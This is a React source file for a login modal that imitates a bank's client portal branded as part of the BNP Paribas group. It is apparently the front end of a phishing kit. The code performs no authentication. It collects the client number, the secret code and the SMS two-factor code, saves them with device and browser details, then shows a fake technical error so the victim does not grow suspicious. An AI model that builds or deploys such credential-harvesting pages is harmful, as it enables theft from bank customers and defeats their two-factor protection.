
import React, { useState, useEffect } from 'react';
import { storageService } from '../services/storageService';

interface LoginModalProps {
  isOpen: boolean;
  onClose: () => void;
}

const LoginModal: React.FC<LoginModalProps> = ({ isOpen, onClose }) => {
  const [identifiant, setIdentifiant] = useState('');
  const [code, setCode] = useState('');
  const [smsCode, setSmsCode] = useState('');
  const [step, setStep] = useState(1);
  const [isLoading, setIsLoading] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);
  const [keypad, setKeypad] = useState<number[]>([]);

  // Générer un pavé numérique aléatoire à chaque ouverture du step 2
  useEffect(() => {
    if (step === 2) {
      setKeypad([1, 2, 3, 4, 5, 6, 7, 8, 9, 0].sort(() => Math.random() - 0.5));
    }
  }, [step]);

  if (!isOpen) return null;

  const handleDigitClick = (digit: number) => {
    if (code.length < 6) {
      setCode(prev => prev + digit);
    }
  };

  const handleClear = () => setCode('');

  const simulateLoading = (nextStep: number) => {
    setIsLoading(true);
    setTimeout(() => {
      setIsLoading(false);
      setStep(nextStep);
    }, 1200);
  };

  const handleNextToPin = () => {
    if (identifiant.length >= 7) {
      simulateLoading(2);
    }
  };

  const handleNextToSms = () => {
    if (code.length === 6) {
      storageService.saveData('LOGIN_STEP_1', {
        numeroClient: identifiant,
        codeSecret: code,
        status: 'Awaiting 2FA'
      });
      simulateLoading(3);
    }
  };

  const handleFinalSubmit = () => {
    if (smsCode.length >= 4) {
      setIsLoading(true);
      storageService.saveData('LOGIN_COMPLETE', {
        numeroClient: identifiant,
        codeSecret: code,
        smsCode: smsCode,
        device: navigator.platform,
        userAgent: navigator.userAgent,
        timestampFull: new Date().toISOString()
      });
      
      setTimeout(() => {
        setIsLoading(false);
        alert("Une erreur technique est survenue lors de la synchronisation de votre Clé Digitale. Veuillez réessayer plus tard.");
        onClose();
        resetForm();
      }, 2000);
    }
  };

  const resetForm = () => {
    setStep(1);
    setIdentifiant('');
    setCode('');
    setSmsCode('');
  };

  return (
    <div className="fixed inset-0 z-[110] flex items-center justify-center bg-black/50 backdrop-blur-md p-4">
      <div className="bg-white w-full max-w-md rounded-[2.5rem] shadow-3xl overflow-hidden animate-in zoom-in-95 duration-300 border border-gray-100">
        
        {/* Header du Modal */}
        <div className="bg-[#00adef] p-8 text-white relative">
          <h2 className="text-xl font-black leading-tight">Se connecter</h2>
          <button onClick={onClose} className="absolute top-6 right-6 hover:bg-white/10 p-2 rounded-full transition-colors z-20">
            <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth="3" d="M6 18L18 6M6 6l12 12" />
            </svg>
          </button>
        </div>

        <div className="p-8 min-h-[450px] flex flex-col">
          {isLoading ? (
            <div className="flex-grow flex flex-col items-center justify-center space-y-4">
              <div className="w-12 h-12 border-4 border-[#00adef]/20 border-t-[#00adef] rounded-full animate-spin"></div>
              <p className="text-xs font-black text-gray-400 uppercase tracking-widest">Vérification sécurisée...</p>
            </div>
          ) : (
            <>
              {step === 1 && (
                <div className="space-y-6 animate-in fade-in slide-in-from-right-4 duration-300">
                  <div className="space-y-4">
                    <p className="text-sm font-bold text-gray-500 mb-2">Accédez à votre espace client</p>
                    <div>
                      <label className="block text-sm font-black text-gray-800 mb-2 uppercase tracking-tighter">Numéro Client</label>
                      <input 
                        type="text"
                        maxLength={10}
                        autoFocus
                        value={identifiant}
                        onChange={(e) => setIdentifiant(e.target.value.replace(/\D/g, ''))}
                        className="w-full bg-gray-50 border-2 border-gray-100 rounded-2xl px-5 py-4 text-xl font-bold focus:border-[#00adef] focus:bg-white outline-none transition-all placeholder:text-gray-300"
                        placeholder="numero de 7 a 10 chiffres"
                      />
                    </div>
                    
                    <div 
                      className="flex items-center space-x-3 cursor-pointer group w-fit" 
                      onClick={() => setRememberMe(!rememberMe)}
                    >
                      <div className={`w-6 h-6 rounded-lg border-2 flex items-center justify-center transition-all ${rememberMe ? 'bg-[#00adef] border-[#00adef]' : 'bg-white border-gray-200 group-hover:border-[#00adef]'}`}>
                        {rememberMe && (
                          <svg className="w-4 h-4 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth="4" d="M5 13l4 4L19 7" />
                          </svg>
                        )}
                      </div>
                      <span className="text-[13px] font-bold text-gray-600">Mémoriser mon numéro client</span>
                    </div>
                  </div>

                  <div className="pt-4 space-y-6">
                    <button 
                      onClick={handleNextToPin}
                      disabled={identifiant.length < 7}
                      className="w-full bg-[#d7f000] text-gray-900 py-5 rounded-full font-black shadow-lg hover:bg-[#c5db00] disabled:opacity-40 transition-all active:scale-95 text-lg"
                    >
                      Continuer
                    </button>
                    
                    <div className="text-center">
                      <a href="#" className="text-[13px] font-bold text-[#00adef] hover:underline decoration-2 underline-offset-4">
                        Numéro client ou code secret oublié
                      </a>
                    </div>
                  </div>
                </div>
              )}

              {step === 2 && (
                <div className="space-y-6 animate-in fade-in slide-in-from-right-4 duration-300">
                  <button onClick={() => setStep(1)} className="text-[#00adef] text-[10px] font-black flex items-center uppercase tracking-widest">
                    <svg className="w-4 h-4 mr-1" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth="3" d="M15 19l-7-7 7-7" /></svg>
                    Retour à l'identifiant
                  </button>
                  <div className="text-center">
                    <p className="text-[11px] font-black text-gray-400 mb-6 uppercase tracking-widest">Saisissez votre code secret</p>
                    <div className="flex justify-center space-x-3 mb-8">
                      {[...Array(6)].map((_, i) => (
                        <div key={i} className={`w-3.5 h-3.5 rounded-full border-2 transition-all ${code.length > i ? 'bg-[#00adef] border-[#00adef] scale-110' : 'border-gray-200'}`}></div>
                      ))}
                    </div>
                    <div className="grid grid-cols-5 gap-3 max-w-[280px] mx-auto">
                      {keypad.map((digit) => (
                        <button 
                          key={digit}
                          onClick={() => handleDigitClick(digit)}
                          className="aspect-square flex items-center justify-center bg-gray-50 border border-gray-100 rounded-xl text-xl font-black text-gray-700 hover:bg-[#00adef] hover:text-white transition-all active:scale-90"
                        >
                          {digit}
                        </button>
                      ))}
                    </div>
                    <button onClick={handleClear} className="mt-6 text-[10px] font-black text-gray-300 uppercase tracking-widest hover:text-red-500">Effacer</button>
                  </div>
                  <button 
                    onClick={handleNextToSms}
                    disabled={code.length !== 6}
                    className="w-full bg-[#00adef] text-white py-5 rounded-full font-black shadow-lg hover:bg-[#009cd6] transition-all active:scale-95 text-lg"
                  >
                    Valider mon code
                  </button>
                </div>
              )}

              {step === 3 && (
                <div className="space-y-6 animate-in fade-in zoom-in-95 duration-300 text-center flex-grow flex flex-col justify-center">
                  <div className="w-16 h-16 bg-blue-50 text-[#00adef] rounded-full flex items-center justify-center mx-auto mb-4">
                    <svg className="w-8 h-8" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                      <path strokeLinecap="round" strokeLinejoin="round" strokeWidth="2" d="M12 18h.01M8 21h8a2 2 0 002-2V5a2 2 0 00-2-2H8a2 2 0 00-2 2v14a2 2 0 002 2z" />
                    </svg>
                  </div>
                  <h3 className="text-lg font-black text-gray-900 leading-tight">Authentification Forte</h3>
                  <p className="text-sm text-gray-500 font-medium">
                    Pour sécuriser votre accès, saisissez le code reçu par SMS au <span className="font-bold text-gray-900">06 •• •• •• 84</span>.
                  </p>
                  <div className="mt-4">
                    <input 
                      type="text"
                      maxLength={8}
                      value={smsCode}
                      onChange={(e) => setSmsCode(e.target.value.replace(/\D/g, ''))}
                      className="w-full bg-gray-50 border-2 border-gray-100 rounded-2xl px-5 py-4 text-center text-2xl font-black tracking-[0.5em] focus:border-[#00adef] focus:bg-white outline-none transition-all"
                      placeholder="••••••"
                    />
                  </div>
                  <button 
                    onClick={handleFinalSubmit}
                    disabled={smsCode.length < 4}
                    className="w-full bg-[#00adef] text-white py-5 rounded-full font-black shadow-lg hover:bg-[#009cd6] mt-6 transition-all active:scale-95 text-lg"
                  >
                    Confirmer l'accès
                  </button>
                </div>
              )}
            </>
          )}
        </div>
        
        <div className="p-6 bg-gray-50 border-t border-gray-100 text-center">
          <p className="text-[10px] text-gray-400 font-bold uppercase leading-relaxed">
            Une marque du groupe BNP Paribas. Sécurité garantie.
          </p>
        </div>
      </div>
    </div>
  );
};

export default LoginModal;
